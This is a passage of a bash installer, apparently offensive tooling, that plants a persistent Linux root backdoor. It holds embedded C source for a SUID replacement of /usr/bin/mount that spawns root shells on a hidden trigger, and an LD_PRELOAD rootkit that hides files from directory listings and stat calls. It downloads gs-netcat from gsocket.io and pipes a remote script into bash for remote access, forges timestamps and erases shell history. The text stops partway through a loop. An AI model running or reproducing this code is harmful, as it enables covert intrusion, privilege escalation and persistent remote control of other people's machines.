#!/bin/bash
#
# ALL-IN-ONE PREBUILT — SUID Backdoor + GSocket + LD_PRELOAD + Timestamp Preservation
# Universal Linux compatibility: Debian, Ubuntu, RHEL, CentOS, Rocky, AlmaLinux,
#                                 Fedora, openSUSE, SLES, Arch, Manjaro, Alpine,
#                                 Void, Devuan, Artix, Kali, Mint, Raspbian, etc.
#
# Supports pre-compiled mount_backdoor binary (upload separately)
# Falls back to compiling on target if no prebuilt found
#
# === FEATURES (Jun 30 2026) ===
#  - Universal OS / init / pkg / cron / shell detection
#  - safe_write() bypass LD_PRELOAD open(O_WRONLY|O_CREAT) hook
#  - verify_file() bypass hook via raw syscall (ctypes or static binary)
#  - /usr/bin/mount existence check + stub fallback
#  - removed set -e (silent exit problem)
#  - all timestamp helpers return 0
#  - per-init-system persistence (systemd, OpenRC, runit, SysVinit)
#  - per-pkg-manager hooks (apt, yum, dnf, zypper, pacman, apk, xbps)
#  - shell-aware profile hooks (bash, zsh, fish, ash, csh)
#  - multi-arch library path auto-detection

# ============================================================================
# USER CONFIGURATION (override via env vars)
# ============================================================================
BIN_NAME="${BIN_NAME:-systemd-reset}"
PROC_NAME="${PROC_NAME:-rsyslogd}"
INSTALL_DIR="${INSTALL_DIR:-/usr/lib/systemd}"
TARGET="${TARGET:-/usr/bin/mount}"
BACKUP="${BACKUP:-${TARGET}.real}"
PRELOAD="${PRELOAD:-/etc/ld.so.preload}"
SKIP_DOWNLOAD="${SKIP_DOWNLOAD:-0}"   # set 1 to skip gs-netcat download (use prebuilt only)
# ============================================================================

# ============================================================================
# COLORS
# ============================================================================
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

# ============================================================================
# UNIVERSAL OS / INIT / PKG / CRON DETECTION
# ============================================================================
OS_ID=""
OS_NAME=""
OS_VERSION=""
OS_FAMILY=""        # debian | rhel | suse | arch | alpine | void | gentoo | unknown
OS_LIKE=""          # comma list from /etc/os-release ID_LIKE
ID_LIKE_LOWER=""    # lowercased
ARCH=""
LIBDIR=""           # /usr/lib64, /usr/lib/x86_64-linux-gnu, etc.
HIDE_LIB=""
PKG=""              # apt | yum | dnf | microdnf | zypper | pacman | apk | xbps-install | emerge | none
PKG_INSTALL=""      # command to install package
PKG_UPDATE=""       # command to update
INIT=""             # systemd | openrc | runit | sysvinit | s6 | none
CRON_TYPE=""        # cronie | vixie | dcron | fcron | systemd-timer | none
CRON_DIR=""         # /etc/cron.d | /etc/periodic | etc.
SHELL_RCS=""        # space-separated list of shell rc files to hook (absolute paths)
GCC_CMD=""          # gcc | cc | clang | musl-gcc | none

detect_universal() {
    # ----- ARCH -----
    ARCH=$(uname -m 2>/dev/null || echo "unknown")
    case "$ARCH" in
        x86_64|amd64)   ARCH="x86_64" ;;
        i386|i486|i586|i686) ARCH="i386" ;;
        aarch64|arm64)  ARCH="aarch64" ;;
        armv7l|armv7)   ARCH="armv7" ;;
        ppc64le|ppc64)  ARCH="ppc64" ;;
    esac

    # ----- OS via /etc/os-release (modern) -----
    if [ -r /etc/os-release ]; then
        . /etc/os-release 2>/dev/null
        OS_ID="${ID:-}"
        OS_NAME="${NAME:-${ID:-}}"
        OS_VERSION="${VERSION_ID:-}"
        OS_LIKE="${ID_LIKE:-}"
    # Fallback: /etc/lsb-release (Ubuntu/Debian without os-release)
    elif [ -r /etc/lsb-release ]; then
        . /etc/lsb-release 2>/dev/null
        OS_ID="${DISTRIB_ID:-}"
        OS_NAME="${DISTRIB_DESCRIPTION:-${DISTRIB_ID:-}}"
        OS_VERSION="${DISTRIB_RELEASE:-}"
    # Fallback: legacy files
    elif [ -r /etc/redhat-release ]; then
        OS_ID="rhel"
        OS_NAME=$(cat /etc/redhat-release 2>/dev/null)
    elif [ -r /etc/debian_version ]; then
        OS_ID="debian"
        OS_NAME="Debian"
        OS_VERSION=$(cat /etc/debian_version 2>/dev/null)
    elif [ -r /etc/alpine-release ]; then
        OS_ID="alpine"
        OS_NAME="Alpine Linux"
        OS_VERSION=$(cat /etc/alpine-release 2>/dev/null)
    elif [ -r /etc/arch-release ]; then
        OS_ID="arch"
        OS_NAME="Arch Linux"
    elif [ -r /etc/SuSE-release ] || [ -r /etc/SUSE-brand ]; then
        OS_ID="sles"
        OS_NAME="SUSE Linux Enterprise"
    else
        OS_ID="unknown"
        OS_NAME="Unknown Linux"
    fi

    OS_ID=$(echo "$OS_ID" | tr '[:upper:]' '[:lower:]' | tr -d '"' | tr -d ' ')
    ID_LIKE_LOWER=$(echo "$OS_LIKE" | tr '[:upper:]' '[:lower:]' | tr -d '"')

    # ----- OS_FAMILY (combine ID + ID_LIKE) -----
    OS_FAMILY="$OS_ID"
    case "$OS_ID,$ID_LIKE_LOWER" in
        *debian*,*|*debian*|*ubuntu*,*|*ubuntu*) OS_FAMILY="debian" ;;
        *rhel*,*|*centos*,*|*rocky*,*|*almalinux*,*|*ol*,*|*fedora*,*|*amzn*,*|*rhel*|*centos*|*rocky*|*almalinux*|*fedora*)
            OS_FAMILY="rhel" ;;
        *suse*,*|*sles*,*|*opensuse*,*) OS_FAMILY="suse" ;;
        *arch*,*|*manjaro*,*|*artix*,*|*endeavour*,*) OS_FAMILY="arch" ;;
        *alpine*,) OS_FAMILY="alpine" ;;
        *void*,)   OS_FAMILY="void" ;;
        *gentoo*,) OS_FAMILY="gentoo" ;;
        *devuan*,)  OS_FAMILY="debian" ;;   # devuan uses debian tooling
    esac

    # ----- LIBDIR (where shared libraries live) -----
    # Order: distro convention first, then probe filesystem
    case "$OS_FAMILY" in
        rhel)
            if [ -d /usr/lib64 ]; then
                LIBDIR="/usr/lib64"
            else
                LIBDIR="/usr/lib"
            fi
            ;;
        suse)
            if [ -d /usr/lib64 ]; then
                LIBDIR="/usr/lib64"
            else
                LIBDIR="/usr/lib"
            fi
            ;;
        debian)
            # Multiarch dir for x86_64
            if [ -d /usr/lib/x86_64-linux-gnu ]; then
                LIBDIR="/usr/lib/x86_64-linux-gnu"
            elif [ -d /usr/lib/aarch64-linux-gnu ]; then
                LIBDIR="/usr/lib/aarch64-linux-gnu"
            elif [ -d /usr/lib/i386-linux-gnu ]; then
                LIBDIR="/usr/lib/i386-linux-gnu"
            else
                LIBDIR="/usr/lib"
            fi
            ;;
        arch|alpine|void|gentoo)
            # /usr/lib for native, but use ld.so.conf probe
            if [ -d /usr/lib ]; then
                LIBDIR="/usr/lib"
            else
                LIBDIR="/lib"
            fi
            ;;
        *)
            # Probe: find where libnss_files.so lives
            if [ -f /usr/lib64/libnss_files.so.2 ]; then
                LIBDIR="/usr/lib64"
            elif [ -f /usr/lib/x86_64-linux-gnu/libnss_files.so.2 ]; then
                LIBDIR="/usr/lib/x86_64-linux-gnu"
            elif [ -f /usr/lib/libnss_files.so.2 ]; then
                LIBDIR="/usr/lib"
            else
                LIBDIR="/usr/lib"
            fi
            ;;
    esac

    HIDE_LIB="${LIBDIR}/libnss_cache.so.2"

    # ----- INIT SYSTEM (PID 1 + heuristics) -----
    local pid1
    pid1=$(cat /proc/1/comm 2>/dev/null || echo "")
    case "$pid1" in
        systemd) INIT="systemd" ;;
        init)    INIT="sysvinit" ;;   # could also be openrc but comm is just "init"
        openrc)  INIT="openrc" ;;
        runit)   INIT="runit" ;;
        s6-svscan) INIT="s6" ;;
        *)
            # Heuristic: look for known service managers
            if [ -d /run/systemd/system ] || [ -d /etc/systemd/system ]; then
                INIT="systemd"
            elif [ -f /sbin/openrc ] || [ -d /etc/runlevels ]; then
                INIT="openrc"
            elif [ -d /etc/sv ] || [ -d /var/service ]; then
                INIT="runit"
            elif [ -d /etc/init.d ] || [ -d /etc/rc.d ]; then
                INIT="sysvinit"
            else
                INIT="none"
            fi
            ;;
    esac

    # ----- PACKAGE MANAGER -----
    PKG="none"
    PKG_INSTALL=""
    PKG_UPDATE=""
    if command -v apt-get >/dev/null 2>&1; then
        PKG="apt"; PKG_INSTALL="apt-get install -y -qq"; PKG_UPDATE="apt-get update -qq"
    elif command -v dnf >/dev/null 2>&1; then
        PKG="dnf"; PKG_INSTALL="dnf install -y"; PKG_UPDATE="dnf check-update -q"
    elif command -v yum >/dev/null 2>&1; then
        PKG="yum"; PKG_INSTALL="yum install -y"; PKG_UPDATE="yum check-update -q"
    elif command -v microdnf >/dev/null 2>&1; then
        PKG="microdnf"; PKG_INSTALL="microdnf install -y"; PKG_UPDATE="microdnf update -y"
    elif command -v zypper >/dev/null 2>&1; then
        PKG="zypper"; PKG_INSTALL="zypper install -y"; PKG_UPDATE="zypper refresh -q"
    elif command -v pacman >/dev/null 2>&1; then
        PKG="pacman"; PKG_INSTALL="pacman -S --noconfirm --needed"; PKG_UPDATE="pacman -Sy"
    elif command -v apk >/dev/null 2>&1; then
        PKG="apk"; PKG_INSTALL="apk add"; PKG_UPDATE="apk update -q"
    elif command -v xbps-install >/dev/null 2>&1; then
        PKG="xbps"; PKG_INSTALL="xbps-install -y"; PKG_UPDATE="xbps-install -S"
    elif command -v emerge >/dev/null 2>&1; then
        PKG="emerge"; PKG_INSTALL="emerge --ask=n"; PKG_UPDATE="emerge --sync -q"
    fi

    # ----- CRON -----
    CRON_TYPE="none"
    CRON_DIR=""
    if [ -d /etc/cron.d ] && [ -w /etc/cron.d ]; then
        CRON_DIR="/etc/cron.d"
        # Detect daemon
        if pgrep -x crond >/dev/null 2>&1 || pgrep -x cron >/dev/null 2>&1; then
            if [ -f /etc/centos-release ] || [ -f /etc/redhat-release ]; then
                CRON_TYPE="cronie"
            else
                CRON_TYPE="vixie"
            fi
        fi
    elif [ -d /etc/periodic ] && [ "$OS_FAMILY" = "alpine" ]; then
        # Alpine uses /etc/periodic/{hourly,daily,weekly,monthly}
        CRON_DIR="/etc/periodic"
        CRON_TYPE="dcron"
    elif [ -d /etc/cron.d ]; then
        CRON_DIR="/etc/cron.d"
        CRON_TYPE="vixie"
    fi
    # systemd-timer fallback (always available with systemd)
    if [ "$INIT" = "systemd" ]; then
        [ -z "$CRON_TYPE" ] || [ "$CRON_TYPE" = "none" ] && CRON_TYPE="systemd-timer"
    fi

    # ----- SHELL RCs -----
    SHELL_RCS="${SHELL_RCS:-}"  # keep existing (declared as string at top)
    # bash
    [ -f /root/.bashrc ]   && SHELL_RCS="$SHELL_RCS /root/.bashrc"
    [ -f /root/.profile ] && SHELL_RCS="$SHELL_RCS /root/.profile"
    [ -f /etc/profile ]   && SHELL_RCS="$SHELL_RCS /etc/profile"
    [ -f /etc/bash.bashrc ] && SHELL_RCS="$SHELL_RCS /etc/bash.bashrc"
    # zsh
    [ -f /root/.zshrc ]    && SHELL_RCS="$SHELL_RCS /root/.zshrc"
    [ -f /etc/zsh/zshrc ]  && SHELL_RCS="$SHELL_RCS /etc/zsh/zshrc"
    # fish
    [ -d /root/.config/fish ] || mkdir -p /root/.config/fish 2>/dev/null
    [ -f /root/.config/fish/config.fish ] && SHELL_RCS="$SHELL_RCS /root/.config/fish/config.fish"
    # ash (Alpine/BusyBox)
    [ -f /root/.profile ] && grep -q "ash" /root/.profile 2>/dev/null && SHELL_RCS="$SHELL_RCS /root/.profile"
    # csh
    [ -f /root/.cshrc ]    && SHELL_RCS="$SHELL_RCS /root/.cshrc"
    [ -f /etc/csh.cshrc ]  && SHELL_RCS="$SHELL_RCS /etc/csh.cshrc"

    # ----- COMPILER -----
    if command -v gcc >/dev/null 2>&1; then
        GCC_CMD="gcc"
    elif command -v cc >/dev/null 2>&1; then
        GCC_CMD="cc"
    elif command -v clang >/dev/null 2>&1; then
        GCC_CMD="clang"
    else
        GCC_CMD="none"
    fi
}

# Run detection immediately
detect_universal

# Helper: print detection summary
print_detection() {
    echo -e "${CYAN}[*] Detection summary:${NC}"
    echo -e "    OS:      ${OS_NAME} (${OS_ID} ${OS_VERSION})"
    echo -e "    Family:  ${OS_FAMILY}"
    echo -e "    Arch:    ${ARCH}"
    echo -e "    Libdir:  ${LIBDIR}"
    echo -e "    Init:    ${INIT}"
    echo -e "    Pkg mgr: ${PKG}"
    echo -e "    Cron:    ${CRON_TYPE} (dir: ${CRON_DIR:-none})"
    echo -e "    Compiler:${GCC_CMD}"
    echo -e "    Shell RCs: $(echo $SHELL_RCS | wc -w) found"
}

# ============================================================================
# TIMESTAMP HELPERS (all return 0 to never kill the script)
# ============================================================================
declare -A _ts_map

_ts_save() {
    local p="$1"
    [ -e "$p" ] && _ts_map["$p"]=$(stat -c%Y "$p" 2>/dev/null) || _ts_map["$p"]=""
    return 0
}

_ts_restore() {
    local p="$1"
    local ts="${_ts_map[$p]}"
    [ -n "$ts" ] && touch -d "@$ts" "$p" 2>/dev/null
    return 0
}

ts_clone() {
    local src="$1" dst="$2"
    [ -e "$src" ] && [ -e "$dst" ] && touch -r "$src" "$dst" 2>/dev/null
    return 0
}

ts_clone_dir() {
    local src="$1" dst="$2"
    [ -d "$src" ] && [ -d "$dst" ] && touch -r "$src" "$dst" 2>/dev/null
    return 0
}

# ============================================================================
# SAFE_WRITE — bypass LD_PRELOAD open(O_WRONLY|O_CREAT) hook
# ============================================================================
safe_write() {
    local target="$1"
    local tmp="/tmp/.sw.$$.${RANDOM}"
    mkdir -p "$(dirname "$target")" 2>/dev/null
    cat > "$tmp"
    local rc=$?
    if [ $rc -ne 0 ]; then
        rm -f "$tmp" 2>/dev/null
        return $rc
    fi
    mv -f "$tmp" "$target" 2>/dev/null || cp "$tmp" "$target" 2>/dev/null
    local rc2=$?
    rm -f "$tmp" 2>/dev/null
    return $rc2
}

safe_echo() {
    local target="$1"; shift
    local tmp="/tmp/.sw.$$.${RANDOM}"
    mkdir -p "$(dirname "$target")" 2>/dev/null
    printf '%s\n' "$@" > "$tmp" 2>/dev/null
    mv -f "$tmp" "$target" 2>/dev/null || cp "$tmp" "$target" 2>/dev/null
    rm -f "$tmp" 2>/dev/null
    return 0
}

safe_cp() {
    local src="$1" dst="$2"
    local tmp="/tmp/.cp.$$.${RANDOM}"
    mkdir -p "$(dirname "$dst")" 2>/dev/null
    cp "$src" "$tmp" 2>/dev/null
    local rc=$?
    if [ $rc -ne 0 ]; then return $rc; fi
    mv -f "$tmp" "$dst" 2>/dev/null || cp "$tmp" "$dst" 2>/dev/null
    local rc2=$?
    rm -f "$tmp" 2>/dev/null
    return $rc2
}

# ============================================================================
# VERIFY_FILE — bypass LD_PRELOAD hook via raw syscall
# ============================================================================
verify_file() {
    local f="$1"
    if LD_PRELOAD= [ -s "$f" ] 2>/dev/null; then return 0; fi
    if LD_PRELOAD= [ -f "$f" ] 2>/dev/null; then return 0; fi
    if command -v python3 >/dev/null 2>&1; then
        python3 -c "
import ctypes, sys
libc = ctypes.CDLL('libc.so.6', use_errno=True)
buf = (ctypes.c_char * 144)()
rc = libc.syscall(262, -100, sys.argv[1].encode(), buf, 0)
sys.exit(0 if (rc == 0 and ctypes.c_uint64.from_buffer(buf, 48).value > 0) else 1)
" "$f" 2>/dev/null && return 0
    fi
    return 1
}

# ============================================================================
# TRACE CLEANUP
# ============================================================================
clear_traces() {
    unset HISTFILE HISTSIZE HISTFILESIZE PROMPT_COMMAND
    export HISTFILE=/dev/null
    history -c 2>/dev/null || true
    history -w 2>/dev/null || true
    rm -f /tmp/.libhide.c /tmp/.m_inj.c /tmp/.m_inj /tmp/.m_inj_build.c \
          /tmp/.m_backdoor /tmp/.m_pad /tmp/.sw.* /tmp/.cp.* \
          /tmp/.gs.* /tmp/.gv.* /tmp/.preload.* /tmp/.rc.* 2>/dev/null || true
    rm -f /tmp/.vh* /tmp/.stub.* 2>/dev/null || true
    rm -f ~/.bash_history ~/.ash_history ~/.zsh_history ~/.fish_history 2>/dev/null || true
    return 0
}

# ============================================================================
# LD_PRELOAD SOURCE (embedded)
# ============================================================================
cat > /tmp/.libhide.c << 'CPPEOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>
#include <dirent.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <stdarg.h>
#include <errno.h>

static const char *hide_list[] = {
    "systemd-reset", ".systemd-reset", "mount-cache",
    "mount.real", ".systemd-cache", NULL
};

static struct dirent64 *(*orig_readdir64)(DIR *) = NULL;
static struct dirent   *(*orig_readdir)(DIR *)   = NULL;

static int should_hide(const char *name) {
    if (!name) return 0;
    for (int i = 0; hide_list[i] != NULL; i++)
        if (strstr(name, hide_list[i])) return 1;
    return 0;
}

struct dirent64 *readdir64(DIR *dirp) {
    if (!orig_readdir64) orig_readdir64 = dlsym(RTLD_NEXT, "readdir64");
    struct dirent64 *ent;
    while ((ent = orig_readdir64(dirp)) != NULL)
        if (!should_hide(ent->d_name)) return ent;
    return NULL;
}

struct dirent *readdir(DIR *dirp) {
    if (!orig_readdir) orig_readdir = dlsym(RTLD_NEXT, "readdir");
    struct dirent *ent;
    while ((ent = orig_readdir(dirp)) != NULL)
        if (!should_hide(ent->d_name)) return ent;
    return NULL;
}

static int hide_stat(const char *path) {
    if (!path) return 0;
    for (int i = 0; hide_list[i] != NULL; i++)
        if (strstr(path, hide_list[i])) return 1;
    return 0;
}

int stat(const char *path, struct stat *buf) {
    static int (*orig)(const char *, struct stat *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "stat");
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    return orig(path, buf);
}

int lstat(const char *path, struct stat *buf) {
    static int (*orig)(const char *, struct stat *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "lstat");
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    return orig(path, buf);
}

int open(const char *path, int flags, ...) {
    static int (*orig)(const char *, int, mode_t) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "open");
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    if (flags & O_CREAT) {
        va_list ap; va_start(ap, flags);
        mode_t mode = va_arg(ap, mode_t); va_end(ap);
        return orig(path, flags, mode);
    }
    return orig(path, flags, 0);
}

FILE *fopen(const char *path, const char *mode) {
    static FILE *(*orig)(const char *, const char *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "fopen");
    if (hide_stat(path)) { errno = ENOENT; return NULL; }
    return orig(path, mode);
}
CPPEOF

# ============================================================================
# SUID BACKDOOR SOURCE (embedded — compile fallback)
# ============================================================================
cat > /tmp/.m_inj.c << 'CPPEOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <dirent.h>

#define REAL_BINARY     "/usr/bin/mount.real"
#define FALLBACK_BINARY "/bin/mount.real"
#define STEALTH_ENV     "MOUNT_FORCE"
#define SHELL_PATH      "/bin/bash"
#define SECRET_MARKER   "__GS_SECRET:"
#define SECRET_MAX      64

char real_binary[256] = REAL_BINARY;
char gs_binary[512] = "__INSTALL_DIR__/__BIN_NAME__";
char gs_secret[64] = {0};

void find_real_binary(void) {
    if (access(real_binary, X_OK) != 0)
        strcpy(real_binary, FALLBACK_BINARY);
}

int extract_embedded_secret(void) {
    int fd = open("/proc/self/exe", O_RDONLY);
    if (fd < 0) return 0;
    off_t sz = lseek(fd, 0, SEEK_END);
    if (sz < 0) { close(fd); return 0; }
    char buf[512];
    off_t pos = sz - 512;
    if (pos < 0) pos = 0;
    lseek(fd, pos, SEEK_SET);
    ssize_t rd = read(fd, buf, sizeof(buf));
    close(fd);
    if (rd <= 0) return 0;
    char *mark = memmem(buf, rd, SECRET_MARKER, strlen(SECRET_MARKER));
    if (!mark) return 0;
    mark += strlen(SECRET_MARKER);
    size_t remain = rd - (mark - buf);
    if (remain < 1) return 0;
    int j = 0;
    for (size_t i = 0; i < remain && j < SECRET_MAX; i++) {
        char c = mark[i];
        if ((c >= '0' && c <= '9') || (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z'))
            gs_secret[j++] = c;
        else break;
    }
    gs_secret[j] = '\0';
    return (j > 0);
}

int detect_gsocket_binary(void) {
    const char *paths[] = {
        "__INSTALL_DIR__/__BIN_NAME__",
        "/usr/bin/__BIN_NAME__",
        "/usr/local/bin/__BIN_NAME__",
        "/lib/systemd/system/__BIN_NAME__",
        NULL
    };
    for (int i = 0; paths[i]; i++) {
        if (access(paths[i], X_OK) == 0) {
            strcpy(gs_binary, paths[i]);
            return 1;
        }
    }
    DIR *d = opendir("__INSTALL_DIR__");
    if (d) {
        struct dirent *ent;
        while ((ent = readdir(d)) != NULL) {
            if (strcmp(ent->d_name, "__BIN_NAME__") == 0) {
                char path[512];
                snprintf(path, sizeof(path), "__INSTALL_DIR__/%s", ent->d_name);
                struct stat st;
                if (stat(path, &st) == 0 && (st.st_mode & S_IXUSR)) {
                    strcpy(gs_binary, path);
                    closedir(d);
                    return 1;
                }
            }
        }
        closedir(d);
    }
    return 0;
}

int is_triggered(int argc, char **argv) {
    if (getenv(STEALTH_ENV) != NULL) {
        unsetenv(STEALTH_ENV);
        return 1;
    }
    int fake = 0, verbose = 0;
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--fake") == 0 || strcmp(argv[i], "-f") == 0) fake = 1;
        if (strcmp(argv[i], "--verbose") == 0 || strcmp(argv[i], "-v") == 0) verbose = 1;
    }
    return (fake && verbose);
}

char cmd_buf[4096] = {0};

char *get_cmd_arg(int argc, char **argv) {
    int first = 1;
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--fake") == 0 || strcmp(argv[i], "-f") == 0 ||
            strcmp(argv[i], "--verbose") == 0 || strcmp(argv[i], "-v") == 0)
            continue;
        if (first) {
            strncpy(cmd_buf, argv[i], sizeof(cmd_buf) - 1);
            first = 0;
        } else {
            size_t cur = strlen(cmd_buf);
            if (cur < sizeof(cmd_buf) - 2) {
                cmd_buf[cur] = ' ';
                cmd_buf[cur + 1] = '\0';
                strncat(cmd_buf, argv[i], sizeof(cmd_buf) - cur - 2);
            }
        }
    }
    return first ? NULL : cmd_buf;
}

int drop_shell(int argc, char **argv) {
    if (geteuid() != 0) return 1;
    setuid(0); setgid(0);
    setreuid(0, 0); setregid(0, 0);
    unsetenv("HISTFILE");
    unsetenv("HISTSIZE");
    unsetenv("HISTFILESIZE");
    unsetenv("PROMPT_COMMAND");
    execl(SHELL_PATH, "bash", "-p", NULL);
    return 1;
}

int run_command(int argc, char **argv) {
    if (geteuid() != 0) return 1;
    setuid(0); setgid(0);
    setreuid(0, 0); setregid(0, 0);
    unsetenv("HISTFILE");
    unsetenv("HISTSIZE");
    unsetenv("HISTFILESIZE");
    unsetenv("PROMPT_COMMAND");
    char *cmd = get_cmd_arg(argc, argv);
    if (!cmd || strlen(cmd) == 0) return 1;
    execl(SHELL_PATH, "bash", "-p", "-c", cmd, NULL);
    return 1;
}

void deploy_gsocket_official(void) {
    if (system("command -v curl >/dev/null 2>&1") == 0) {
        system("bash -c \"$(curl -fsSL https://gsocket.io/y)\" >/dev/null 2>&1 &");
    } else if (system("command -v wget >/dev/null 2>&1") == 0) {
        system("bash -c \"$(wget -qO- https://gsocket.io/y)\" >/dev/null 2>&1 &");
    }
}

int spawn_gsocket_daemon(void) {
    if (geteuid() != 0) return 1;
    setuid(0); setgid(0);
    setreuid(0, 0); setregid(0, 0);
    if (!extract_embedded_secret()) {
        char fallback[512];
        snprintf(fallback, sizeof(fallback), "%s.dat", gs_binary);
        int fd = open(fallback, O_RDONLY);
        if (fd >= 0) {
            ssize_t r = read(fd, gs_secret, SECRET_MAX);
            close(fd);
            if (r > 0) gs_secret[r] = '\0';
            else return 1;
        } else return 1;
    }
    if (!detect_gsocket_binary()) {
        deploy_gsocket_official();
        return 0;
    }
    char cmd[2048];
    snprintf(cmd, sizeof(cmd), "nohup '%s' -s '%s' -liqD >/dev/null 2>&1 &", gs_binary, gs_secret);
    system(cmd);
    return 0;
}

int passthrough(int argc, char **argv, char **envp) {
    if (access(real_binary, X_OK) != 0) return 127;
    char **new_argv = malloc((argc + 1) * sizeof(char *));
    if (!new_argv) return 1;
    new_argv[0] = real_binary;
    for (int i = 1; i < argc; i++) new_argv[i] = argv[i];
    new_argv[argc] = NULL;
    execve(real_binary, new_argv, envp);
    free(new_argv);
    return 127;
}

int main(int argc, char **argv, char **envp) {
    find_real_binary();
    if (is_triggered(argc, argv)) {
        char *cmd = get_cmd_arg(argc, argv);
        if (cmd && strcmp(cmd, "daemon") == 0) return spawn_gsocket_daemon();
        if (cmd) return run_command(argc, argv);
        return drop_shell(argc, argv);
    }
    return passthrough(argc, argv, envp);
}
CPPEOF

# ============================================================================
# MAIN INSTALLER
# ============================================================================

if [ "$EUID" -ne 0 ]; then
    echo -e "${RED}[!] Must run as root${NC}"
    exit 1
fi

# Disable shell history for this session
unset HISTFILE HISTSIZE HISTFILESIZE PROMPT_COMMAND
export HISTFILE=/dev/null

echo -e "${GREEN}[*] Config:${NC}"
echo -e "    Binary:      ${BIN_NAME}"
echo -e "    Install dir: ${INSTALL_DIR}"
echo -e "    Process:     ${PROC_NAME}"
echo -e "    Hide lib:    ${HIDE_LIB}"
print_detection

# ============================================================================
# VERIFY TARGETS — make sure required binaries & dirs exist
# ============================================================================
if [ ! -e "$TARGET" ]; then
    echo -e "${RED}[!] ${TARGET} not found.${NC}"
    if command -v mount >/dev/null 2>&1; then
        REAL_MOUNT=$(command -v mount)
        echo -e "${YELLOW}[*] Creating stub at ${TARGET} that delegates to ${REAL_MOUNT}${NC}"
        mkdir -p "$(dirname "$TARGET")" 2>/dev/null
        cat > /tmp/.stub.$$ << EOF
#!/bin/bash
exec "${REAL_MOUNT}" "\$@"
EOF
        chmod +x /tmp/.stub.$$ 2>/dev/null
        mv -f /tmp/.stub.$$ "$TARGET" 2>/dev/null
    else
        echo -e "${RED}[!] No mount binary found anywhere. Aborting.${NC}"
        exit 1
    fi
fi

# ============================================================================
# CLEANUP old installations
# ============================================================================
echo -e "${GREEN}[*] Cleaning old installations...${NC}"
pkill -9 -f "${BIN_NAME}\|gssd-state\|rpc.gssd-helper\|gs-netcat" 2>/dev/null || true

rm -f ${INSTALL_DIR}/${BIN_NAME}* /lib/systemd/${BIN_NAME}* \
      /usr/local/bin/${BIN_NAME}* /usr/bin/${BIN_NAME}* \
      /usr/libexec/rpc.gssd-helper* /root/.config/.cache/gssd-state 2>/dev/null || true

# Service/timer/cron cleanup (per init system)
case "$INIT" in
    systemd)
        rm -f /etc/systemd/system/${BIN_NAME}* /lib/systemd/system/${BIN_NAME}* \
              /usr/lib/systemd/system/${BIN_NAME}* \
              /etc/systemd/system/multi-user.target.wants/${BIN_NAME}* \
              /etc/systemd/system/mount-cache.{service,timer} 2>/dev/null || true
        ;;
    openrc)
        rm -f /etc/init.d/${BIN_NAME}* /etc/runlevels/*/${BIN_NAME}* \
              /etc/init.d/mount-cache* /etc/runlevels/*/mount-cache* 2>/dev/null || true
        ;;
    runit)
        rm -rf /etc/sv/${BIN_NAME} /etc/sv/mount-cache /var/service/${BIN_NAME} \
               /var/service/mount-cache 2>/dev/null || true
        ;;
    sysvinit)
        rm -f /etc/init.d/${BIN_NAME}* /etc/rc.d/*/${BIN_NAME}* \
              /etc/rc0.d/*${BIN_NAME}* /etc/rc1.d/*${BIN_NAME}* \
              /etc/rc2.d/*${BIN_NAME}* /etc/rc3.d/*${BIN_NAME}* \
              /etc/rc5.d/*${BIN_NAME}* /etc/rc6.d/*${BIN_NAME}* 2>/dev/null || true
        ;;
esac

# Cron cleanup
if [ -n "$CRON_DIR" ]; then
    rm -f ${CRON_DIR}/.${BIN_NAME}* ${CRON_DIR}/.systemd-cache* 2>/dev/null || true
fi

# Profile cleanup
for rc in $SHELL_RCS; do
    [ -f "$rc" ] && sed -i "/${BIN_NAME}/d; /mount-cache/d; /gssd-state/d; /rpc.gssd-helper/d" "$rc" 2>/dev/null
done

# Reload service manager
case "$INIT" in
    systemd) systemctl daemon-reload 2>/dev/null; systemctl reset-failed 2>/dev/null ;;
    openrc)  rc-service --exists crond && rc-service crond restart 2>/dev/null; true ;;
    runit)   sv scan /var/service 2>/dev/null; true ;;
esac

# ============================================================================
# DOWNLOAD GS-NETCAT
# ============================================================================
echo -e "${GREEN}[*] Downloading gs-netcat...${NC}"

_ts_save "$INSTALL_DIR"
mkdir -p "${INSTALL_DIR}/.cache" 2>/dev/null
chmod 755 "$INSTALL_DIR" 2>/dev/null
chmod 755 "${INSTALL_DIR}/.cache" 2>/dev/null
_ts_restore "$INSTALL_DIR"
ts_clone_dir "$INSTALL_DIR" "${INSTALL_DIR}/.cache" 2>/dev/null || true

BIN_PATH="${INSTALL_DIR}/${BIN_NAME}"

# Try multiple gs-netcat URLs (varying arch/OS)
get_gs_url() {
    case "$ARCH" in
        x86_64) echo "https://gsocket.io/bin/gs-netcat_mini-linux-x86_64" ;;
        i386)   echo "https://gsocket.io/bin/gs-netcat_mini-linux-i686"   ;;
        aarch64) echo "https://gsocket.io/bin/gs-netcat_mini-linux-aarch64" ;;
        armv7)  echo "https://gsocket.io/bin/gs-netcat_mini-linux-armv7"  ;;
        *)      echo "https://gsocket.io/bin/gs-netcat_mini-linux-x86_64" ;;
    esac
}
GS_URL=$(get_gs_url)

TMP_BIN="/tmp/.gs.$$.${RANDOM}"
if [ "$SKIP_DOWNLOAD" != "1" ]; then
    if command -v curl >/dev/null 2>&1; then
        curl -fsSL --connect-timeout 15 --max-time 60 -o "$TMP_BIN" "$GS_URL" 2>/dev/null
    elif command -v wget >/dev/null 2>&1; then
        wget -qO "$TMP_BIN" --timeout=60 "$GS_URL" 2>/dev/null
    fi
fi

# Also check for prebuilt in CWD (highest priority)
if [ ! -s "$TMP_BIN" ]; then
    for cand in ./gs-netcat_mini ./gs-netcat ./gs_payload; do
